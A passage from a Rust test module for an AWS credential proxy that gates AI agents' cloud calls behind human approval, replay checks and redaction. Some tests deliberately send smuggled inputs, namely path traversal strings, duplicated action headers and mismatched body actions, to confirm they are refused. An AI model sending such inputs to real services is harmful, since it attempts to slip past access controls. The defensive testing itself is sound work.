        );
        let associate = call_of(
            "ec2",
            Method::POST,
            "/",
            None,
            &form,
            b"Action=AssociateAddress&AllocationId=eipalloc-1&InstanceId=i-0a",
        )
        .unwrap();
        assert_eq!(
            associate.resources[0],
            "arn:aws:ec2:us-east-1:123456789012:elastic-ip/eipalloc-1"
        );
        // Any other resource it names: unknown
        let bodies: [&[u8]; 3] = [
            b"Action=RunInstances&ImageId=ami-1&InstanceType=t3.micro",
            b"Action=CreateVolume&BlockDeviceMapping.1.Ebs.SnapshotId=snap-1",
            b"Action=TerminateInstances&InstanceId.1=i-0a%2F..",
        ];
        for body in bodies {
            let call = call_of("ec2", Method::POST, "/", None, &form, body).unwrap();
            assert!(
                call.resources.contains(&UNKNOWN_RESOURCE.to_string()),
                "{:?}",
                call.resources
            );
        }
    }

    #[tokio::test]
    async fn expired_card_then_retry_opens_a_new_card() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let (ask, person) = person();
        let app = gated(
            tokens,
            port,
            entries,
            (capabilities(), ask, Duration::from_secs(5)),
        );
        person.answer.send(Asked::Expired).unwrap();
        let (status, body) = send(&app, ec2_attempt(&token, TERMINATE, 1)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("Nobody answered"), "{body}");

        person.answer.send(Asked::Expired).unwrap();
        let (status, _) = send(&app, ec2_attempt(&token, TERMINATE, 2)).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert_eq!(person.cards.lock().unwrap().len(), 2, "asked again");
        assert!(seen.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn replay_while_the_original_is_held_joins_and_runs_once() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let (ask, person) = person();
        let app = gated(
            tokens,
            port,
            entries,
            (capabilities(), ask, Duration::from_secs(10)),
        );
        let (parts, _) = ec2_attempt(&token, TERMINATE, 1).into_parts();
        let copy = || {
            let mut request = axum::http::Request::builder()
                .method(parts.method.clone())
                .uri(parts.uri.clone());
            for (name, value) in &parts.headers {
                request = request.header(name, value);
            }
            request.body(Body::from(TERMINATE)).unwrap()
        };
        let original = in_background(&app, copy());
        let replay = in_background(&app, copy());
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert_eq!(person.cards.lock().unwrap().len(), 1, "joined");

        person.answer.send(Asked::Approved).unwrap();
        let mut statuses = [original.await.unwrap().0, replay.await.unwrap().0];
        statuses.sort();
        assert_eq!(statuses, [StatusCode::OK, StatusCode::SERVICE_UNAVAILABLE]);
        assert_eq!(seen.lock().unwrap().len(), 1, "ran once");

        // Once it ran, the copy is a replay
        let (status, body) = send(&app, copy()).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("already ran once"), "{body}");
        assert_eq!(seen.lock().unwrap().len(), 1);
    }

    #[tokio::test]
    async fn ungranted_read_is_403_and_logged() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries.clone());
        let request = signed_as(
            &placeholder_access_key_id(&token),
            &token,
            "POST",
            "/aws/sigv4/",
            &[
                ("content-type", "application/x-amz-json-1.1"),
                ("x-amz-target", "Logs_20140328.DescribeLogStreams"),
            ],
            b"{\"logGroupName\":\"app\"}",
            ("logs", "us-east-1"),
            HOST,
        );
        let response = app.clone().oneshot(request).await.unwrap();
        assert_eq!(response.status(), StatusCode::FORBIDDEN);
        assert_eq!(
            response.headers()["x-amzn-errortype"],
            "AccessDeniedException"
        );
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        let entries = entries.lock().unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].target, "logs:DescribeLogStreams us-east-1");
        assert_eq!(entries[0].status, Some(403));
        assert!(!entries[0].allowed);
    }

    #[tokio::test]
    async fn upstream_expired_token_says_log_in_again() {
        let (port, seen) = fake_aws(StatusCode::BAD_REQUEST, EXPIRED_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries);
        let (status, body) = send(
            &app,
            ec2(&token, "Action=DescribeInstances&Version=2016-11-15"),
        )
        .await;
        assert_eq!(seen.lock().unwrap().len(), 1);
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("<Code>ExpiredToken</Code>"), "{body}");
        assert!(body.contains("Log in again"), "{body}");
        assert!(!body.contains("security token included"), "not AWS's words");
    }

    #[tokio::test]
    async fn repeated_steering_headers_are_refused() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries.clone());

        let mut twice = ec2(&token, "Action=TerminateInstances&Version=2016-11-15");
        twice
            .headers_mut()
            .append(header::CONTENT_TYPE, "text/plain".parse().unwrap());
        assert_eq!(send(&app, twice).await.0, StatusCode::BAD_REQUEST);

        let mut target = signed_as(
            &placeholder_access_key_id(&token),
            &token,
            "POST",
            "/aws/sigv4/",
            &[
                ("content-type", "application/x-amz-json-1.1"),
                ("x-amz-target", "Logs_20140328.DescribeLogGroups"),
            ],
            b"{}",
            ("logs", "us-east-1"),
            HOST,
        );
        target.headers_mut().append(
            "x-amz-target",
            "Logs_20140328.DeleteLogGroup".parse().unwrap(),
        );
        assert_eq!(send(&app, target).await.0, StatusCode::BAD_REQUEST);

        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
        assert!(entries.lock().unwrap().iter().all(|e| !e.allowed));
    }

    #[tokio::test]
    async fn body_action_must_match_query_action() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries);
        let request = signed_as(
            &placeholder_access_key_id(&token),
            &token,
            "POST",
            "/aws/sigv4/?Action=DescribeInstances&Version=2016-11-15",
            &[("content-type", FORM)],
            b"Action=TerminateInstances&InstanceId.1=i-1",
            ("ec2", "us-east-1"),
            HOST,
        );
        let (status, body) = send(&app, request).await;
        assert_eq!(status, StatusCode::BAD_REQUEST);
        assert!(body.contains("more than one AWS action"), "{body}");
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
    }

    #[tokio::test]
    async fn unsigned_content_type_is_refused() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let app = proxy(tokens, port, entries);
        // Signed without a content type, which is added afterwards
        let mut request = signed_as(
            &placeholder_access_key_id(&token),
            &token,
            "POST",
            "/aws/sigv4/?Action=DescribeInstances&Version=2016-11-15",
            &[],
            b"Action=TerminateInstances",
            ("ec2", "us-east-1"),
            HOST,
        );
        request
            .headers_mut()
            .insert(header::CONTENT_TYPE, "text/plain".parse().unwrap());
        assert_eq!(send(&app, request).await.0, StatusCode::BAD_REQUEST);
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
    }

    #[tokio::test]
    async fn aws_text_and_arns_never_reach_the_agent() {
        // The session can't be made: STS's words stay on the host
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let (tokens, token, entries) = setup();
        let failing: SessionFn = Arc::new(|_, _, _| {
            Box::pin(async {
                Err("User: arn:aws:sts::123456789012:assumed-role/sso/me is not authorized to perform: sts:AssumeRole on resource: arn:aws:iam::123456789012:role/nandi-agents".to_string())
            })
        });
        let app = proxy_with(tokens, port, entries.clone(), failing);
        let (status, body) = send(
            &app,
            ec2(&token, "Action=DescribeInstances&Version=2016-11-15"),
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(seen.lock().unwrap().is_empty());

        // AWS refuses the call: only its code comes back
        let (port, _seen) = fake_aws(StatusCode::FORBIDDEN, DENIED_BODY).await;
        let (tokens, token, denied_entries) = setup();
        let app = proxy(tokens, port, denied_entries.clone());
        let (denied_status, denied) = send(
            &app,
            ec2(&token, "Action=DescribeInstances&Version=2016-11-15"),
        )
        .await;
        assert_eq!(denied_status, StatusCode::FORBIDDEN);
        assert!(
            denied.contains("<Code>UnauthorizedOperation</Code>"),
            "{denied}"
        );

        let logged = serde_json::to_string(&*entries.lock().unwrap()).unwrap()
            + &serde_json::to_string(&*denied_entries.lock().unwrap()).unwrap();
        for text in [&body, &denied, &logged] {
            assert!(!text.contains("arn:"), "{text}");
            assert!(!text.contains("123456789012"), "{text}");
            assert!(!text.contains("not authorized"), "{text}");
        }
    }

    #[test]
    fn s3_resources_are_cleaned_for_the_log() {
        assert_eq!(
            log_text("arn:aws:s3:::b/a\nb\rc", 256),
            "arn:aws:s3:::b/abc"
        );
        assert_eq!(log_text(&"k".repeat(1000), 256).len(), 256);
    }

    #[test]
    fn actions_named_twice_must_agree() {
        let mut headers = HeaderMap::new();
        headers.insert(header::CONTENT_TYPE, FORM.parse().unwrap());
        let body = b"Action=DescribeInstances";
        assert_eq!(
            rpc_action(Protocol::Ec2, "/", None, &headers, body).unwrap(),
            "DescribeInstances"
        );
        assert!(rpc_action(
            Protocol::Ec2,
            "/",
            Some("Action=TerminateInstances"),
            &headers,
            body
        )
        .is_err());
        headers.insert("x-amz-target", "X.TerminateInstances".parse().unwrap());
        assert!(rpc_action(Protocol::Ec2, "/", None, &headers, body).is_err());
        assert!(rpc_action(Protocol::Ec2, "/", None, &HeaderMap::new(), b"").is_err());
        assert!(rpc_action(
            Protocol::Ec2,
            "/other",
            Some("Action=DescribeInstances"),
            &HeaderMap::new(),
            b""
        )
        .is_err());
    }

    #[test]
    fn s3_paths_mean_one_object() {
        let none = HeaderMap::new();
        let scope = ArnScope::new(None, "us-east-1");
        let call = |method: &Method, rest: &str, query: Option<&str>| {
            s3_call(method, rest, query, &none, &scope)
        };
        let get = call(&Method::GET, "/reports/2026/q3.csv", None).unwrap();
        assert_eq!(get.action, "GetObject");
        assert_eq!(get.resources, ["arn:aws:s3:::reports/2026/q3.csv"]);
        let list = call(&Method::GET, "/reports", Some("list-type=2&prefix=a")).unwrap();
        assert_eq!(list.action, "ListObjectsV2");
        assert_eq!(list.resources, ["arn:aws:s3:::reports"]);
        assert!(call(&Method::GET, "/reports/a", Some("acl")).is_err());
        // Buckets: listing all, one's region, whether one is there
        let buckets = call(&Method::GET, "/", Some("x-id=ListBuckets")).unwrap();
        assert_eq!(buckets.action, "ListBuckets");
        assert!(buckets.resources.is_empty());
        assert!(call(&Method::GET, "/", Some("x-id=GetObject")).is_err());
        assert!(call(&Method::DELETE, "/", None).is_err());
        let location = call(&Method::GET, "/reports", Some("location")).unwrap();
        assert_eq!(location.action, "GetBucketLocation");
        assert_eq!(location.resources, ["arn:aws:s3:::reports"]);
        assert!(call(&Method::GET, "/reports", Some("location&prefix=a")).is_err());
        assert_eq!(
            call(&Method::HEAD, "/reports", None).unwrap().action,
            "HeadBucket"
        );
        // Multipart uploads and copies stay refused
        assert!(call(&Method::POST, "/reports/big.bin", Some("uploads")).is_err());
        // The partition follows the region
        let china = ArnScope::new(None, "cn-north-1");
        let get = s3_call(&Method::GET, "/rpt/k", None, &none, &china).unwrap();
        assert_eq!(get.resources, ["arn:aws-cn:s3:::rpt/k"]);
        for path in [
            "/reports/public/../secret",
            "/reports/public/%2e%2e/secret",
            "/a\\b",
        ] {
            assert!(!safe_path(path), "{path}");
        }
        assert!(safe_path("/reports/q3%20final.csv"));
    }

    #[test]
    fn parses_only_sigv4_headers() {
        let auth = parse_authorization(
            "AWS4-HMAC-SHA256 Credential=nandi-0123456789abcdef/20261226/us-east-1/ec2/aws4_request, SignedHeaders=content-type;host;x-amz-date, Signature=0000000000000000000000000000000000000000000000000000000000000000",
        )
        .unwrap();
        assert_eq!(auth.service, "ec2");
        assert_eq!(auth.region, "us-east-1");
        assert_eq!(auth.signed_headers, ["content-type", "host", "x-amz-date"]);
        assert!(parse_authorization("Bearer token").is_none());
        assert!(parse_authorization(
            "AWS4-HMAC-SHA256 Credential=k/20261226/us-east-1/ec2/other, SignedHeaders=host, Signature=00"
        )
        .is_none());
    }

    #[tokio::test]
    async fn a_build_token_is_refused_with_403() {
        let (port, seen) = fake_aws(StatusCode::OK, OK_BODY).await;
        let tokens = ProxyTokens::default();
        let guard = tokens.issue_temporary("build:layer:x");
        let (ask, _person) = person();
        let app = gated(
            tokens,
            port,
            Arc::default(),
            (capabilities(), ask, Duration::from_secs(10)),
        );

        let (status, body) = send(
            &app,
            ec2(guard.token(), "Action=DescribeInstances&Version=2016-11-15"),
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(body.contains("AccessDenied"), "{body}");
        assert!(
            body.contains(super::super::build_registries::REFUSED),
            "{body}"
        );
        assert!(seen.lock().unwrap().is_empty(), "nothing reached AWS");
    }
}
